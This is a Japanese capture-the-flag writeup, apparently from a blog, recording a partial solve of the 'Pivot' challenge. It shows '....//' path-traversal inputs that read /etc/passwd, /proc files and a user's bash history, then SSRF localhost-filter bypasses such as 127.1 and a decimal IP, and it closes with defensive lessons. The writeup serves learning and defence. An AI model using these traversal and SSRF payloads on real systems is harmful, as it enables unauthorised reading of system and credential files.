---
title: "....// でパスのすり抜け（途中まで）｜BSides Algiers 2k26 Pivot writeup"
slug: bsides-2k26-pivot
date: 2026-12-22
kind: writeup
field: security
summary: "解き切れていない問題の、途中までの記録。read の相対パスの抜け道でファイルを読み、fetch の宛先検査の甘さと、中で待ち受ける管理用アプリを見つけたところで中断した。"
comment: "解き切れなかったのは悔しい。でも途中まででも残しておけば、次に同じ形を見たときの手がかりになるはず。"
draft: false
status: "🟢 公開中（2026/12/22）"
---

BSides Algiers 2k26 CTF の misc の問題「Pivot」の writeup。解き切れていない。途中までの記録で、ファイルを読める穴と宛先検査の甘さを確かめたところまでを書く。

> You said you can hack into any system, right?
> Prove it.

- 接続先: 大会のページで「Start Instance」を押すと `ncat --ssl-verify <ホスト> 443` が出る（チームごとのサーバー、30 分で切れる。1 回の接続は 10 分まで）
- 配布物: なし
- タグ: zip-slip, misc, path-traversal, ssrf

**解けなかった問題。** 調べたところまでを記録する。フラグには届いていない。

## 最初に見たもの

```
+-------------+
|  P I V O T  |
+-------------+

commands:
  read <path>    read a file from files/
  fetch <url>    fetch a url
  exit
```

## 確かめたこと

### 1. `read` は `files/` の外も読める（path traversal）

```
> read ../../etc/passwd
[*] reading files/etc/passwd          ← "../" が消されている
[-] not found
> read /etc/passwd
[-] absolute paths are not allowed
> read ....//....//etc/passwd
[*] reading files/../../etc/passwd    ← 消したあとに "../" が残る
```

`../` を 1 回だけ消す作りなので、`....//` と書くと、真ん中の `../` が消えたあとに `../` が残る。階層を 6 つにすると `/etc/passwd` が読めた。

```
> read ....//....//....//....//....//....//etc/passwd
root:x:0:0:root:/root:/bin/bash
...
sysadmin:x:1001:1001::/home/sysadmin:/bin/bash
app:x:1002:1002::/opt/app:/usr/sbin/nologin
```

### 2. サービスのソース

`/proc/self/cmdline` から `python3 /opt/app/app.py` と分かり、それを読んだ。

```python
def do_read(path):
    if path.startswith("/"):
        say("[-] absolute paths are not allowed")
        return
    path = unquote(path.replace("../", ""))      # 1 回消すだけ。そのあと URL デコードもする
    ...
    data = f.read(LIMIT + 1)                     # 4096 バイトまで。バイナリは表示しない

def do_fetch(url):
    ...
    host = urlsplit(url).hostname or ""
    if host in ("localhost", "127.0.0.1"):        # 文字列の一致で 2 つだけ断る
        say("[-] blocked: no localhost allowed")
        return
    p = subprocess.run(
        ["curl", "-sSi", "--max-time", "2", "--proto", "=http,gopher",
         "--max-filesize", "65536", "--url", url], ...)
```

### 3. `fetch` の宛先の検査は甘い（SSRF）

- `http://localhost/` と `http://127.0.0.1/` は断られる。
- `http://127.1/`、`http://0.0.0.0/`、`http://[::1]/`、`http://2130706433/` は検査を通る（80 番は閉じていたので「connection refused」）。
- 外への名前解決はできない（`http://example.com/` は「could not resolve host」）。
- 許されているのは http と gopher。

### 4. コンテナの中に別のサービスがある

`/proc/net/tcp` に、`127.0.0.1` で待ち受けている番号があった。

```
0: 0100007F:227C ... 0A ...  1001     ← 127.0.0.1 の 0x227C = 8828 番、利用者 1001（sysadmin）
1: 00000000:0539 ... 0A ...  1002     ← 1337 番（この対話サービス自身）
```

プロセスの一覧（`/proc/<番号>/cmdline`）:

```
python3 -m uvicorn admin:app --app-dir /opt/admin --host 127.0.0.1 --port 8828 --log-level critical
```

### 5. `sysadmin` の操作の履歴

`/home/sysadmin/.bash_history` が読めた。管理用アプリを起動した跡（`ADMIN_TOKEN` を環境変数に入れて uvicorn を起動、番号は 8000〜8999 の乱数）と、`cat /opt/backup/restore.py` があった。

## 止まったところ

ここまでで調査を中断した。管理用アプリのソース（`/opt/admin`）と `/opt/backup/restore.py` は読んでおらず、管理用アプリには一度もつないでいない。

タグの zip-slip（zip を展開するときに、中のファイル名の `../` を確かめず、展開先の外に書いてしまう穴）は、まだ出てきていない。履歴に出てくる `restore.py` のあたりが関係しそうだが、確かめていない。

## ここまでの学び

- `../` を 1 回消すだけの対策は、`....//` で抜けられる。消すなら無くなるまで繰り返すか、正規化したあとのパスが決めたフォルダの下にあるかを確かめる。
- 宛先の検査を文字列の一致でやると、同じ宛先の別の書き方（`127.1`、`0.0.0.0`、`[::1]`、10 進の IP）で抜けられる。
- `/proc` が読めると、動いているプロセス・待ち受けている番号・環境変数まで分かる。ファイルを読めるだけの穴でも、得られる情報は多い。
